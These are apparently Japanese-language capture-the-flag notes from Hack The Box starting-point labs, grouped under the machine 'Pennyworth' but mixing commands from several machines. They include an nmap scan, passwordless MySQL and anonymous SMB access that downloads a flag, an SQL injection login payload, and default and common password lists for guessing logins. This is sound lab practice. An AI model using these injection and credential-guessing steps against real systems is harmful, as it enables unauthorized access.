# Machine - Pennyworth

イントロのマシン
 
 CIA(Confidentiality Integrity Availability)

## port scan

#ポート8080  #httpd 

```text
┌──(kali㉿kali)-[~/htb/pennyworth]
└─$ nmap -sV -sC -Pn pennyworth.htb                               
Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower.
Starting Nmap 7.91 ( https://nmap.org ) at 2021-11-13 21:57 EST
Nmap scan report for pennyworth.htb (10.129.70.75)
Host is up (0.18s latency).
Not shown: 998 closed ports
PORT     STATE    SERVICE     VERSION
1068/tcp filtered instl_bootc
8080/tcp open     http        Jetty 9.4.39.v20210325
| http-robots.txt: 1 disallowed entry 
|_/
|_http-server-header: Jetty(9.4.39.v20210325)
|_http-title: Site doesn't have a title (text/html;charset=utf-8).

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 28.98 seconds
                                                                
```

## Enumulation

```text
┌──(kali㉿kali)-[~/htb/Crocodile]
└─$ gobuster dir  crocodile.htb -w ~/wordlist/common.txt                                     
```


## Access

FTPに繋いでみる。

```text
┌──(kali㉿kali)-[~/htb/Crocodile]
└─$ ftp crocodile.htb                                                         
```

MySQLに繋いでみる。
```text
$mysql -u root -h 10.129.182.210
```

RemoteDesctopに繋いでみる。
```text
┌─[htb-meruneru@htb-4ygdk8b8dx]─[~]
└──╼ $xfreerdp /v:10.129.185.113 /cert:ignore /u:Administrator
```

SMBに繋いでみる。
```text
┌─[htb-meruneru@htb-4ygdk8b8dx]─[~]
└──╼ $smbclient -L 10.129.185.108 
Enter WORKGROUP\htb-meruneru's password: 

	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	IPC$            IPC       Remote IPC
	WorkShares      Disk     

┌─[✗]─[htb-meruneru@htb-4ygdk8b8dx]─[~]
└──╼ $smbclient  //10.129.185.108/WorkShares
Enter WORKGROUP\htb-meruneru's password: 
Try "help" to get a list of possible commands.
smb: \> 
smb: \> ls
  .                                   D        0  Mon Mar 29 08:22:01 2021
  ..                                  D        0  Mon Mar 29 08:22:01 2021
  Amy.J                               D        0  Mon Mar 29 09:08:24 2021
  James.P                             D        0  Thu Jun  3 08:38:03 2021

smb: \> get Amy.J\worknotes.txt 
getting file \Amy.J\worknotes.txt of size 94 as Amy.J\worknotes.txt (0.3 KiloBytes/sec) (average 0.3 KiloBytes/sec)
smb: \> get James.P\flag.txt 
getting file \James.P\flag.txt of size 32 as James.P\flag.txt (0.1 KiloBytes/sec) (average 0.2 KiloBytes/sec)
smb: \> 

```

ブラウザにログインして、ログイン画面でSQL Injectionしてみる。
```text
username: admin '#
password: tekitou
```

ブラウザにログインして、それっぽいID/PWで試し見る
```text
admin:admin
guest:guest
user:user
root:root
administrator:password
```

[The top 10 most common passwords list 2021](https://cybernews.com/best-password-managers/most-common-passwords/) を試し見る。
```text
123456
123456789
qwerty
password
12345
qwerty123
1q2w3e
12345678
111111
1234567890
```